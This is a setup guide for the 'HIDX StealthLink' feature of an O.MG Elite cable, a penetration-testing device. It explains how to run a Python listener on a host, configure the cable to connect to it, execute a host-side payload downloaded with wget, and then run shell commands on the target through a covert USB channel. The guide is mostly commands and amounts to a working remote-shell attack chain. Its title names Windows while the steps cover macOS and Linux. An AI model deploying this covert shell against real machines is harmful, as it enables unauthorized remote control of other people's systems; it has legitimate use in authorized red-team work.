# HIDX StealthLink - Windows Python Interactive Shell

- [HIDX StealthLink - Windows Python Interactive Shell](#hidx-stealthlink---windows-python-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Deploy the Universal Python Listener the follow these steps:](#2-deploy-the-universal-python-listener-the-follow-these-steps)
    - [Information Gathered:](#information-gathered)
  - [3. Configuring the O.MG Device](#3-configuring-the-omg-device)
    - [Information Gathered:](#information-gathered-1)
    - [Visual Example of Configuration:](#visual-example-of-configuration)
  - [4. Setting up the payload](#4-setting-up-the-payload)
  - [5. Preparing the Host](#5-preparing-the-host)
  - [8. Connecting to the shell](#8-connecting-to-the-shell)


## 1. Getting Started
 - Required is an O.MG Elite Device with v.3+ firmware, otherwise these features will not be available. 
 - You *must* have a target host that can listen for the StealthLink connection 
 - The O.MG Elite device must be flashed and configured to run in `Station` mode, [instructions can be found here](https://github.com/O-MG/O.MG-Firmware/wiki#flash-the-omg-device).
 - The cross platform shell implementation is written in `Python 3` and meant to be a reference implementation on how you can utilize on any platform `libusb` to communicate via the HIDX Stealth Link Shell. 

## 2. Deploy the Universal Python Listener the follow these steps:
 - We will be using a Linux Host we will be using `Ubuntu 22.04` for this guide. 
   - Installing or setting up a macOS system is not covered here. 
   - You may use A VPS as well if desired.
   - *The tool can be installed on Windows, but that is not covered here.*
 - Make sure the desired port can be used. _You may need to adapt your firewall settings_
    For example if we use TCP Port 1234, you could do:
    ```bash
    sudo iptables -I INPUT -m tcp -p tcp --dport 1234 -j ACCEPT
    ```
- Ensure Python3 and screeen is installed by doing:
  ```bash
  sudo apt update
  sudo apt install -y python3 python3-pip screen
  ```
- Confirm Python3 is installed and version is **greater or equal to 3.8**:
  ```bash
  $python3 --version
  Python 3.11.4
  ```
- Download the Universal Python Client Listener named `stealthlink-client-universal.py` from the [O.MG Firmware Repo HIDX Folder](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX/python).
  - Note: To Download directly to your server click `Raw` you will directed to the raw github content page: `https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py`. Copy this URL
  - On the macOS system you will be using type the following
    ```bash
    wget https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py
    ```
- Once you've downloaded the Universal Client, it is time to launch it. Start by opening screen by typing the command:
  ```bash
  screen
  ```
- Once screen is launched it will open a new shell type the following:
  ```bash
  python3 stealthlink-client-universal.py 0.0.0.0 1234
  ```
  Note: This instructs the client to listen on all addresses on port TCP 1234

- If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
  ```
  Server Listening on 0.0.0.0:1234
  ```
  Once a client connects you should see:
  ```
  Client connected from 1.2.3.4:37481
  ```
### Information Gathered:

Make sure to copy the IP address of the system! 

## 3. Configuring the O.MG Device
- Browse the web administration page and navigate to the ⛭Settings menu and select `USB` tab
- Take note of the VID and PID values you assigned to your device, as you will need them in a moment. 
_Note: Default is Vendor ID is `D3C0` and Product ID is `D34D`_
-  Scroll down to the HIDX Settings section and configure the desired IP and Port. Use the  IP of the device macOS system created above.
_Note: You must use a valid IPv4 address and TCP Port which the O.MG device can connect to_
- Click the "Change Settings" button
- Toggle on `HIDX TCP`
- Toggle on `HIDX AutoStart at Boot`
 
**Your cable is configured for "HIDX Stealth Link: Covert Proxy" usage...**

### Information Gathered: 

Ensure you copy the VENDOR and PRODUCT IDs! 

### Visual Example of Configuration:

![OMG Settings HIDX Options](https://i.imgur.com/mv6c8g0.png)


## 4. Setting up the payload

There are multiple ways to deploy or deliver the payload to the target host, described here is taking the script and converting it to DuckyScript3-Style Syntax. . Our proof of concept, written in Python, can be downloaded here [`stealthlink-host-universal.py PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/stealthlink-host-universal.py). We will be running it directly.




## 5. Preparing the Host

For this tutorial we'll be presuming macOS 12 or greater and that [homebrew](https://brew.sh/) is installed.

- Install python3 by running
  ```brew install python3
  ```
- Create a Virtual Environment
  ```bash
  mkdir ~/payload
  python3 -m venv ~/payload/.venv
  source ~/payload/.venv/bin/activate
  ```
- Download the script:
  ```bash
  wget https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-host-universal.py 
  ```
- Finally, run the python tool:
  ```
  sudo python3 stealthlink-host-universal.py
  ```

## 8. Connecting to the shell

- Once the payload has been exceuted on the target host, go back to the listener host as describe in step 2.
- If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
  ```
  Server Listening on 0.0.0.0:1234
  ```
  Once a client connects you should see:
  ```
  Client connected from 1.2.3.4:37481
  ```
- You now may run `sh` commands on the host
- For example some commands you can run:
  ```
  ip addr
  whoami
  ls
  ```
